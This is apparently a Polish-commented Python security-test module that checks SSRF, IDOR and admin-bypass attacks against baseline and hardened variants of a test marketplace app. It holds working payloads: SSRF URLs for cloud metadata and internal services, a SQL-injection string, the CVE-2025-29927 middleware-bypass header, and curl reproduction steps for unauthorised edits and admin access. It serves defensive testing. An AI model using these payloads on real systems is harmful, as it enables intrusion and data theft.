"""T06: SSRF (variant-aware), T07: IDOR, T08: Admin bypass."""
import logging
import time

from ..base import BaseScenario, ScenarioResult
from ..utils.auth import AuthSession

log = logging.getLogger(__name__)


class T06_SSRF(BaseScenario):
    """T06: SSRF – variant-aware params and targets.

    Różne warianty mają różne parametry API:
    - baseline/master: /api/exchange-rate?api_url=<URL>
    - hardened: /api/exchange-rate?currency=<CODE> (allowlista)

    Detekcja: szuka sygnałów SSRF (wyciek danych) ORAZ różnic w
    statusie HTTP / treści między próbą SSRF a próbą kontrolną.
    """

    id = "T06"
    name = "SSRF"
    category = "OWASP A01:2025 (Broken Access Control — SSRF)"
    stride = ["I", "T"]

    SSRF_TESTS = {
        "baseline": [
            ("api_url", "http://169.254.169.254/latest/meta-data/", "AWS metadata"),
            ("api_url", "http://postgres:5432/", "PostgreSQL"),
            ("api_url", "http://localhost:3000/api/admin/users", "admin API"),
            ("api_url", "http://localhost:3000/", "app root (self-SSRF)"),
        ],
        "master": [
            ("api_url", "http://169.254.169.254/latest/meta-data/", "AWS metadata"),
            ("api_url", "http://postgres:5432/", "PostgreSQL"),
            ("api_url", "http://localhost:3000/", "app root (self-SSRF)"),
        ],
        "hardened": [
            # Hardened only exposes ?currency= with allowlista
            ("currency", "EUR", "legitimate → oczekiwane 200"),
            ("currency", "", "empty → oczekiwane 400"),
            ("currency", "INR", "not in allowlist → oczekiwane 400"),
            ("currency", "EUR; DROP TABLE users", "injection attempt → 400"),
            ("currency", "USD", "in allowlist → 200"),
            ("currency", "GBP", "in allowlist → 200"),
            ("currency", "CHF", "in allowlist → 200"),
        ],
    }

    # Sygnały SSRF — szukane w odpowiedzi z endpointu
    SSRF_SIGNALS = [
        "ami-id", "instance-id", "iam/security", "ec2",          # AWS metadata
        "listings", "title", "description", "ogłoszeń", "users",  # app data
        "admin", "moderacja",                                       # admin panel
        "postgresql", "postgres", "drizzle",                       # DB
    ]

    def run_auto(self) -> ScenarioResult:
        result = ScenarioResult(
            id=self.id, name=self.name, category=self.category, stride=self.stride,
            variant=self.variant, target_url=self.target_url,
            started_at="", ended_at="", duration_seconds=0,
            exploited=False, severity="none",
        )
        steps = []
        successful_targets = []

        tests = self.SSRF_TESTS.get(self.variant, self.SSRF_TESTS["master"])

        with AuthSession(self.target_url, self.variant) as auth:
            # Najpierw: próba kontrolna (nie-podejrzany URL) żeby mieć baseline
            try:
                control_resp = auth.session.get(
                    auth.url("/api/exchange-rate"),
                    params={"api_url": "http://127.0.0.1:1/", "currency": "USD"} if self.variant != "hardened" else {"currency": "USD"},
                    timeout=10,
                )
                control_status = control_resp.status_code
                control_body = control_resp.text[:500].lower()
                steps.append(f"Kontrola: HTTP {control_status}")
            except Exception:
                control_status = None
                control_body = ""

            for param_name, target_value, description in tests:
                steps.append(f"\n--- Test: {param_name}={target_value} ({description}) ---")
                try:
                    t0 = time.time()
                    resp = auth.session.get(
                        auth.url("/api/exchange-rate"),
                        params={param_name: target_value},
                        timeout=30,  # dłuższy timeout na SSRF
                    )
                    elapsed = time.time() - t0
                    body = resp.text[:1500]
                    body_lower = body.lower()

                    steps.append(f"HTTP {resp.status_code}, time={elapsed:.1f}s")

                    if resp.status_code in (400, 403, 422):
                        steps.append("🟢 ODPORNY: walidacja/allowlista odrzuciła")
                        continue

                    # 1. Sygnały SSRF w treści
                    found_signals = [s for s in self.SSRF_SIGNALS if s in body_lower]
                    signal_str = f" → sygnały: {found_signals}" if found_signals else ""
                    steps.append(f"  Body ({len(body)}B): {body[:200]}{signal_str}")

                    # 2. Różnica w porównaniu do kontroli
                    diff_from_control = (
                        control_status is not None
                        and resp.status_code != control_status
                        and resp.status_code not in (400, 403, 422)
                    )

                    # 3. Timeout/różnica czasu
                    time_anomaly = elapsed > 5 and "pg_sleep" not in body

                    if found_signals:
                        successful_targets.append({
                            "param": param_name, "value": target_value,
                            "signals": found_signals,
                        })
                        steps.append(f"🔴 PODATNY: wyciek danych SSRF: {found_signals}")
                    elif diff_from_control:
                        steps.append(f"⚠️  Nietypowy status {resp.status_code} vs kontrola {control_status}")
                        successful_targets.append({
                            "param": param_name, "value": target_value,
                            "anomaly": f"status={resp.status_code} vs control={control_status}",
                        })
                        steps.append("🔴 PODATNY: anomalia SSRF")
                    elif time_anomaly and "pg_sleep" not in body:
                        steps.append(f"⚠️  Długi czas: {elapsed:.1f}s")
                        # To może być SSRF (timeout na wewnętrznym zasobie)
                    else:
                        steps.append("🟢 Brak sygnałów SSRF")

                except Exception as e:
                    steps.append(f"Błąd: {e}")

        result.exploited = len(successful_targets) > 0
        result.severity = "high" if result.exploited else "none"
        result.evidence = {
            "successful_targets": successful_targets,
            "variant_tests": self.variant,
            "control_status": control_status,
        }
        result.steps_taken = steps
        result.raw_output = "\n".join(steps)
        return result

    def manual_steps(self) -> list[str]:
        cmds = [
            "# === T06: SSRF (manual reproduction) ===",
            f"# Target: {self.target_url}  Variant: {self.variant}",
        ]
        if self.variant == "hardened":
            cmds += [
                "",
                "# Hardened: test allowlisty currency",
                "# Legitimate:",
                f'curl -s "{self.target_url}/api/exchange-rate?currency=EUR" | python3 -m json.tool | head -5',
                "",
                "# Should be rejected (not in allowlist):",
                f'curl -s -o /dev/null -w "%{{http_code}}" "{self.target_url}/api/exchange-rate?currency=INR"',
                "# Expected: 400",
            ]
        else:
            cmds += [
                "",
                "# Baseline/Master: test api_url parameter",
                f'curl -s "{self.target_url}/api/exchange-rate?api_url=http://169.254.169.254/latest/meta-data/" | head -c 500',
                "# If returns instance metadata → VULNERABLE",
                "",
                "# Test internal PostgreSQL access",
                f'curl -s "{self.target_url}/api/exchange-rate?api_url=http://postgres:5432/" -o /dev/null -w "%{{http_code}}"',
                "# If 200 with PG response → VULNERABLE",
            ]
        return cmds


def _find_first_id(data):
    if isinstance(data, dict):
        if data.get("id"):
            return data["id"]
        for value in data.values():
            found = _find_first_id(value)
            if found:
                return found
    if isinstance(data, list):
        for item in data:
            found = _find_first_id(item)
            if found:
                return found
    return None


class T07_IDOR(BaseScenario):
    """T07: dostęp do ogłoszenia innego użytkownika.

    Logika: user1 tworzy ogłoszenie, user2 próbuje je edytować/usunąć.
    """

    id = "T07"
    name = "IDOR"
    category = "OWASP A01:2025 (Broken Access Control)"
    stride = ["I", "E"]

    def run_auto(self) -> ScenarioResult:
        result = ScenarioResult(
            id=self.id, name=self.name, category=self.category, stride=self.stride,
            variant=self.variant, target_url=self.target_url,
            started_at="", ended_at="", duration_seconds=0,
            exploited=False, severity="none",
        )
        steps = []
        successful_ops = []

        # Krok 1: user1 tworzy ogłoszenie
        listing_id = None
        with AuthSession(self.target_url, self.variant) as auth1:
            if not auth1.login("user1"):
                result.error = "Nie udało się zalogować user1"
                steps.append("❌ Login user1 failed")
                result.steps_taken = steps
                return result
            steps.append("✓ Zalogowano user1")

            body = {
                "title": "IDOR victim listing",
                "description": "Opis ofiary do testu IDOR",
                "price": "100.00",
                "currency": "PLN",
            }
            author_id = auth1.current_user_id()
            if auth1.is_baseline and author_id:
                body["authorId"] = author_id
            resp = auth1.session.post(
                auth1.url("/api/listings"),
                json=body,
                timeout=10,
            )
            steps.append(f"POST /api/listings → HTTP {resp.status_code}")
            if resp.status_code not in (200, 201):
                result.error = f"Tworzenie listingu nieudane: HTTP {resp.status_code} — {resp.text[:200]}"
                steps.append(f"❌ {result.error}")
                result.steps_taken = steps
                return result
            try:
                listing_id = _find_first_id(resp.json())
                steps.append(f"User1 utworzył ogłoszenie: {listing_id}")
            except Exception as e:
                steps.append(f"❌ Błąd parsowania ID: {e}")
                pass

        if not listing_id:
            result.error = "Nie udało się utworzyć ogłoszenia przez user1"
            steps.append("❌ Nie utworzono listingu")
            result.steps_taken = steps
            return result

        # Krok 2: user2 próbuje czytać, edytować, usuwać
        with AuthSession(self.target_url, self.variant) as auth2:
            if not auth2.login("user2"):
                result.error = "Nie udało się zalogować user2"
                steps.append("❌ Login user2 failed")
                result.steps_taken = steps
                return result
            steps.append("✓ Zalogowano user2")

            # Read
            r_read = auth2.session.get(auth2.url(f"/api/listings/{listing_id}"), timeout=10)
            steps.append(f"\n[READ] HTTP {r_read.status_code}")

            # Edit (próba zmiany ceny)
            r_edit = auth2.session.put(
                auth2.url(f"/api/listings/{listing_id}"),
                json={"price": "0.01", "title": "PRZEJĘTE"},
                timeout=10,
            )
            steps.append(f"[EDIT] HTTP {r_edit.status_code}: {r_edit.text[:200]}")
            if r_edit.status_code in (200, 204):
                successful_ops.append("EDIT")
                steps.append("🔴 PODATNY: user2 edytuje ogłoszenie user1")

            # Delete
            r_del = auth2.session.delete(auth2.url(f"/api/listings/{listing_id}"), timeout=10)
            steps.append(f"[DELETE] HTTP {r_del.status_code}")
            if r_del.status_code in (200, 204):
                successful_ops.append("DELETE")
                steps.append("🔴 PODATNY: user2 usuwa ogłoszenie user1")

            if not successful_ops:
                steps.append("\n🟢 ODPORNY: edit/delete odrzucone")

        result.exploited = len(successful_ops) > 0
        result.severity = "critical" if "DELETE" in successful_ops else "high" if successful_ops else "none"
        result.evidence = {"successful_operations": successful_ops, "victim_listing_id": listing_id}
        result.steps_taken = steps
        result.raw_output = "\n".join(steps)
        return result

    def manual_steps(self) -> list[str]:
        return [
            "# === T07: IDOR (manual reproduction) ===",
            f"# Target: {self.target_url}  Variant: {self.variant}",
            "",
            "# 1. Login as user1 (victim) and create a listing",
            f'CSRF1=$(curl -s {self.target_url}/api/auth/csrf | grep -oP \'"csrfToken":"([^"]+)"\' | cut -d\'"\' -f4)',
            f'curl -c /tmp/t07-user1.txt -X POST {self.target_url}/api/auth/callback/credentials \\',
            '  -d "email=jan@nextmarket.test&password=User123!&csrfToken=$CSRF1"',
            "",
            '# 2. Create a listing as user1',
            f'LISTING_ID=$(curl -b /tmp/t07-user1.txt -X POST {self.target_url}/api/listings \\',
            '  -H "Content-Type: application/json" \\',
            '  -d \'{"title":"IDOR-VICTIM","description":"victim","price":"100","currency":"PLN"}\' \\',
            '  | grep -oP \'"id":"([^"]+)"\' | head -1 | cut -d\'"\' -f4)',
            'echo "Listing ID: $LISTING_ID"',
            "",
            "# 3. Login as user2 (attacker)",
            f'CSRF2=$(curl -s {self.target_url}/api/auth/csrf | grep -oP \'"csrfToken":"([^"]+)"\' | cut -d\'"\' -f4)',
            f'curl -c /tmp/t07-user2.txt -X POST {self.target_url}/api/auth/callback/credentials \\',
            '  -d "email=anna@nextmarket.test&password=User123!&csrfToken=$CSRF2"',
            "",
            "# 4. Try to edit user1's listing as user2",
            f'curl -b /tmp/t07-user2.txt -X PUT "{self.target_url}/api/listings/$LISTING_ID" \\',
            '  -H "Content-Type: application/json" \\',
            '  -d \'{"price":"0.01","title":"STOLEN"}\'',
            "# If 200/204 → VULNERABLE (IDOR) | If 403 → MITIGATED",
        ]


class T08_AdminBypass(BaseScenario):
    """T08: próba dostępu do /admin/* bez sesji i jako zwykły user.

    Dodatkowo: próba historycznego bypass CVE-2025-29927 (x-middleware-subrequest).
    """

    id = "T08"
    name = "Admin bypass"
    category = "OWASP A01:2025 (Broken Access Control)"
    stride = ["E"]

    ADMIN_PATHS = [
        "/admin",
        "/admin/users",
        "/admin/listings",
        "/api/admin/users",
        "/api/admin/listings",
    ]

    BYPASS_HEADERS = [
        {},  # bez nagłówków — baseline
        {"x-middleware-subrequest": "middleware:middleware:middleware:middleware:middleware"},  # CVE-2025-29927
        {"Next-Router-Prefetch": "1", "RSC": "1"},
        {"X-Forwarded-Host": "evil.example.com"},
    ]

    def run_auto(self) -> ScenarioResult:
        result = ScenarioResult(
            id=self.id, name=self.name, category=self.category, stride=self.stride,
            variant=self.variant, target_url=self.target_url,
            started_at="", ended_at="", duration_seconds=0,
            exploited=False, severity="none",
        )
        steps = []
        accessible = []

        with AuthSession(self.target_url, self.variant) as auth:
            # Bez sesji — próba bypass
            for path in self.ADMIN_PATHS:
                for headers in self.BYPASS_HEADERS:
                    headers_label = ",".join(headers.keys()) or "no-session"
                    try:
                        r = auth.session.get(
                            auth.url(path),
                            headers=headers,
                            timeout=10,
                            allow_redirects=False,
                        )
                        steps.append(f"GET {path} [{headers_label}] -> {r.status_code}")

                        if r.status_code == 200:
                            body = r.text.lower()
                            admin_signals = ["admin", "users", "użytk", "moderation", "delete user", "ban ", "ogłosz"]
                            if any(s in body for s in admin_signals):
                                accessible.append({"path": path, "bypass": headers_label})
                                steps.append("  🔴 PODATNY: dostęp do panelu admina!")
                    except Exception as e:
                        steps.append(f"  Błąd: {e}")

            # Jako zwykły user
            if auth.login("user1"):
                steps.append("✓ Zalogowano jako user1 do testu admin bypass")
                for path in ["/admin", "/admin/users", "/admin/listings"]:
                    try:
                        r = auth.session.get(auth.url(path), timeout=10, allow_redirects=False)
                        steps.append(f"GET {path} [normal-user] -> {r.status_code}")
                        if r.status_code == 200:
                            body = r.text.lower()
                            admin_signals = ["admin", "users", "użytk", "moderation", "delete user", "ban ", "ogłosz"]
                            if any(s in body for s in admin_signals):
                                accessible.append({"path": path, "bypass": "normal-user"})
                                steps.append("  🔴 PODATNY: zwykły user widzi panel admina!")
                    except Exception as e:
                        steps.append(f"  Błąd: {e}")
            else:
                steps.append("Nie udało się zalogować normal-user; pominięto")

        result.exploited = len(accessible) > 0
        result.severity = "critical" if result.exploited else "none"
        result.evidence = {"accessible_paths": accessible}
        result.steps_taken = steps
        result.raw_output = "\n".join(steps)
        return result

    def manual_steps(self) -> list[str]:
        return [
            "# === T08: Admin Bypass (manual reproduction) ===",
            f"# Target: {self.target_url}  Variant: {self.variant}",
            "",
            "# 1. Try admin paths without auth",
            f'curl -s -o /dev/null -w "%{{http_code}}" {self.target_url}/admin',
            f'curl -s -o /dev/null -w "%{{http_code}}" {self.target_url}/admin/users',
            "# If 200 (not 307/302) → VULNERABLE",
            "",
            "# 2. Try CVE-2025-29927 bypass header",
            f'curl -s -o /dev/null -w "%{{http_code}}" \\',
            '  -H "x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware" \\',
            f'  {self.target_url}/admin',
            "# If 200 → VULNERABLE to middleware bypass",
            "",
            "# 3. Login as regular user and try admin",
            f'CSRF=$(curl -s {self.target_url}/api/auth/csrf | grep -oP \'"csrfToken":"([^"]+)"\' | cut -d\'"\' -f4)',
            f'curl -c /tmp/t08-cookies.txt -X POST {self.target_url}/api/auth/callback/credentials \\',
            '  -d "email=jan@nextmarket.test&password=User123!&csrfToken=$CSRF"',
            f'curl -b /tmp/t08-cookies.txt -s -o /dev/null -w "%{{http_code}}" {self.target_url}/admin/users',
            "# If 200 with admin content → VULNERABLE | If 307 → MITIGATED",
        ]
